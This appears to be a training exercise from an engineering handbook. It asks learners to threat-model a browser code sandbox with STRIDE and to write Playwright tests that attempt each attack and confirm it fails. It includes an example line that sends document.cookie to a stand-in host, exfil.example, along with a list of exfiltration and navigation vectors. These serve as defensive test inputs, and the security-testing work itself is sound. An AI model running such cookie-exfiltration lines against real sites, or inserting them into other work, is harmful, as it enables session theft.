# Exercise 10: Threat-model the sandbox

> **Level:** 3 Advanced
> **Time:** 6 to 10 hours
> **Draws on:** [Threat modelling the Hoist sandbox](../04-systems/03-threat-modelling-the-sandbox.md), [Security fundamentals for web engineers](../04-systems/02-web-security-fundamentals.md), [Testing strategy and the pyramid](../03-quality/01-testing-strategy.md)
> **Summary:** Write a full STRIDE threat model of the sandbox, with a test for each mitigation.

## Goal

Produce a threat model for Hoist's code sandbox (data flow, assets, trust boundaries and a STRIDE table) and back every mitigation with an automated test that attempts the attack and confirms it fails. "The sandbox is secure" becomes a list of specific claims, each with a test you can run.

## Background

Hoist runs code written by anyone, in the browser where someone is signed in. The spec's design: console mode in a Web Worker the host terminates after 5 seconds; DOM and canvas modes in an `<iframe sandbox="allow-scripts">` from `srcdoc`, never with `allow-same-origin`, under a Content-Security-Policy that blocks all network access; `fetch` replaced by a mock; host and sandbox talking only through a validated `postMessage` protocol. The acceptance criteria say learner code must not read cookies, storage or the parent page, or make network requests, with tests attempting each; and an infinite loop, a console flood and a deep recursion must each end with a friendly message and a responsive page.

"Learner code" includes code the learner did not write. The playground shares code by link, and a crafted link opened by a signed-in user is the most realistic attacker here.

STRIDE is a checklist of threat categories: **S**poofing, **T**ampering, **R**epudiation, **I**nformation disclosure, **D**enial of service and **E**levation of privilege.

One subtlety first. The sandboxed iframe has an opaque origin, so it cannot reach the page's cookies or storage. A Web Worker created by the page runs in the page's *own* origin, so unless the design prevents it, worker code could open the site's IndexedDB or send same-origin requests carrying cookies. Your model must say how console mode closes this gap (for example, creating the worker inside the opaque-origin frame, or locking down globals before learner code runs), and your tests must prove it.

## Constraints

- Use Hoist's runner if it exists. Otherwise build a minimal harness to the design in `SPEC.md`: a host page, a `srcdoc` iframe with `sandbox="allow-scripts"` and a CSP meta tag, a worker mode, and a `postMessage` channel.
- Playwright against real browsers: Chromium at least, and Firefox and WebKit if you can, since sandboxing is a browser feature.
- One test per mitigation in step 5, in every run mode where the attack applies.
- Tests assert the absence of harm (no request sent, no secret received), not merely that an error was thrown.
- No real external hosts. Watch for requests to a reserved name such as `exfil.example`.

## Steps

1. **Describe the data flow**: learner or share link, editor, runner, loop guard, sandbox via `postMessage`, back to host, then console, preview and checker; host to server with the session cookie. Mark where untrusted data enters.

2. **List the assets**: the session cookie, progress and saved code in IndexedDB and on the server, the host page's DOM (a fake log-in form drawn there would be convincing), the browser's responsiveness, and Hoist's reputation as safe to open.

3. **Draw the trust boundaries**, at least host and sandbox, sandbox and network, browser and server, and say which side learner code is on in each run mode.

4. **Fill in the STRIDE table** with columns for category, threat, asset, boundary, mitigation and proving test. Expect 10 to 20 rows. Where a category has few entries, say so rather than padding.

5. **Write the attack tests**, in each mode where they apply:
   - **Cookie read:** `document.cookie` is empty or inaccessible, and no cookie value reaches the host.
   - **Storage read:** `localStorage`, `sessionStorage` and `indexedDB.open` on the site's database fail or see only the per-project shim.
   - **Parent DOM access:** `parent.document`, `top.document` and `window.opener` fail.
   - **Exfiltration:** `fetch`, `XMLHttpRequest`, `WebSocket`, `new Image().src`, a CSS `background-image` and `navigator.sendBeacon` to `exfil.example` send nothing.
   - **Top navigation:** `top.location = "https://exfil.example"` leaves the host page in place.
   - **Infinite loop, console flood (a hundred thousand lines), deep recursion:** each ends with a friendly message while the host stays clickable.

   *Illustrative sketch, not code from the repository.*

   ```ts
   import { test, expect, type Page } from "@playwright/test";

   declare function runInSandbox(page: Page, code: string, mode: "console" | "dom"): Promise<void>;

   test("an image request cannot leak data out of the dom sandbox", async ({ page }) => {
     const leaked: string[] = [];
     page.on("request", (req) => {
       if (new URL(req.url()).hostname.endsWith("exfil.example")) leaked.push(req.url());
     });
     await page.goto("/harness");
     await runInSandbox(page, `new Image().src = "https://exfil.example/?c=" + document.cookie;`, "dom");
     expect(leaked).toEqual([]);
   });
   ```

   `runInSandbox` should resolve only after the sandbox reports it has finished, plus a short grace period for late requests.

6. **Prove each test can fail.** On a branch, weaken its mitigation (add `allow-same-origin`, drop the CSP, skip the loop guard, create the worker from the page) and confirm it goes red. A security test that has never failed has proven nothing.

7. **Write the residual risks**: what is unmitigated or partly mitigated, and why you accept it.

## Acceptance criteria

- [ ] The model has a data-flow description, assets, per-mode trust boundaries and a STRIDE table with a test on every mitigation row.
- [ ] The worker-origin gap is identified, with how console mode closes it.
- [ ] Every attack in step 5 has a Playwright test in each mode where it applies.
- [ ] Exfiltration tests assert no request reached `exfil.example`.
- [ ] Loop, flood and recursion tests assert a friendly message and a responsive host.
- [ ] Each test is recorded failing with its mitigation removed.
- [ ] A residual-risk section lists what is accepted and why.

## Stretch goals

- Run the suite on Chromium, Firefox and WebKit and record any behavioral differences.
- Model a share link that draws a fake Hoist log-in page inside the preview. What mitigates it, if anything?
- Have a second iframe post well-formed messages to the host, and prove the `event.source` check rejects them.

## Self-review rubric

| Criterion | 0 — not yet | 1 — working | 2 — senior |
|---|---|---|---|
| System description | Vague | Data flow and boundaries | Per-mode boundaries, entry points and the share-link attacker explicit |
| Threat coverage | Obvious threats only | Every STRIDE category considered | Non-obvious threats found: worker origin, spoofed messages, UI spoofing |
| Mitigation evidence | Claims | A test per mitigation | Tests assert absence of effect and were each seen failing |
| Availability | Ignored | Loop, flood, recursion tested | Host responsiveness asserted, not just the message |
| Residual risk | Not stated | Listed | Reasons, owners and revisit triggers |
| Communication | Hard to follow | Readable | A reviewer could approve or challenge each row without asking you |

## Reflection questions

1. Which threat surprised you, and which step surfaced it?
2. Where do two layers cover one threat? Was each layer tested on its own?
3. How will this model stay current as the runner changes, and who owns it?
4. Explain the worker-origin gap to a junior engineer in three sentences.

Back to the [practice set](README.md) or the [Hoist engineering handbook](../README.md).
